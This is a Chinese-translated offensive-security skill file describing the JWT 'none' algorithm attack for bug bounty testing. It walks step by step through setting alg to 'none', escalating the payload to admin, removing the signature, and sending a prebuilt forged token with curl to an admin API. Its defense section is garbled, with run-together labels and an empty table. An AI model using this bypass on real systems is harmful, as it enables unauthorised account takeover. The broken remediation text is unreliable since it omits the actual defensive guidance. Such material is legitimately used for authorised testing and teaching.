---
name: jwt-null-signature
title: JWT 'None' 算法绕过
description: 通过实施 'None' 算法攻击来利用 JSON Web Token（JWT）。本技能详细说明当服务器错误地接受 `alg` 头部设置为 `none` 的 JWT 时，如何绕过身份认证机制，使攻击者能够在没有有效签名的情况下伪造令牌。
platforms: [all]
severity_hint: 按实际影响评估（原难度：beginner）
tags: [jwt, authentication-bypass, none-algorithm, web-vulnerabilities, api-security]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/apis/jwt-null-signature/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# JWT 'None' 算法绕过

## 使用场景
- 在评估使用 JWT 进行身份认证与授权的 Web 应用或微服务时使用。
- 特别是在分析 JWT 实现的初始阶段，用于检查令牌验证中的基础配置缺陷。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：捕获并解码令牌

拦截包含你的 JWT 的有效请求（通常位于 `Authorization: Bearer <token>` 头部或 Cookie 中）。JWT 由三个以句点分隔的 base64-url 编码部分组成：`Header.Payload.Signature`。

```bash
# 概念：解码头部与载荷 Token: eyJhbGciOiJIUzI1NiIsInR5cCI...
echo "eyJhbGciOiJIUzI1NiIsInR5cCI..." | base64 -d
# 头部输出：{"alg":"HS256","typ":"JWT"}
```

### 阶段 2：将头部修改为 'None' 算法

更改头部中的 `alg` 值。服务器可能会接受字符串 "none" 的各种变体。

```json
// {"alg": "none", "typ": "JWT"}
// 可尝试的其他变体："None"、"NONE"、"nOnE"
```
将此修改后的头部重新编码为 Base64-URL 格式（确保无填充 `=`）。

### 阶段 3：修改载荷（权限提升）

修改载荷以提升权限或冒充其他用户。

```json
// {"sub": "admin", "iat": 1516239022, "admin": true}
```
将此修改后的载荷重新编码为 Base64-URL 格式。

### 阶段 4：构造并发送伪造令牌

组合新的头部与载荷，追加一个尾部句点，但**完全移除签名**。

```text
# [Base64_Header_None].[Base64_Payload_Admin].
```

使用 Burp Suite 或 curl 携带新令牌发送请求。

```bash
# curl -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImlhdCI6MTUxNjIzOTAyMiwiYWRtaW4iOnRydWV9." http://target.local/api/admin
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Capture JWT ] --> B[Decode Header & Payload ]
    B --> C[Change alg to 'none' ]
    C --> D[Modify Payload ]
    D --> E[Re-encode (No Signature) ]
    E --> F{Bypass Successful? ]}
    F -->|Yes| G[Privilege Escalated ]
    F -->|No| H[Try other JWT attacks ]
```


## 🔵 蓝队检测与防御
- **强制执行算法验证**：**库配置**：**显式拒绝 'None'**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
JWT 空签名 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高收益链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已核实披露赏金案例

## 参考资料
- PortSwigger：[JWT 算法](https://portswigger.net/web-security/jwt)
- RFC 7519：[JSON Web Token（JWT）](https://datatracker.ietf.org/doc/html/rfc7519)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/apis/jwt-null-signature/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
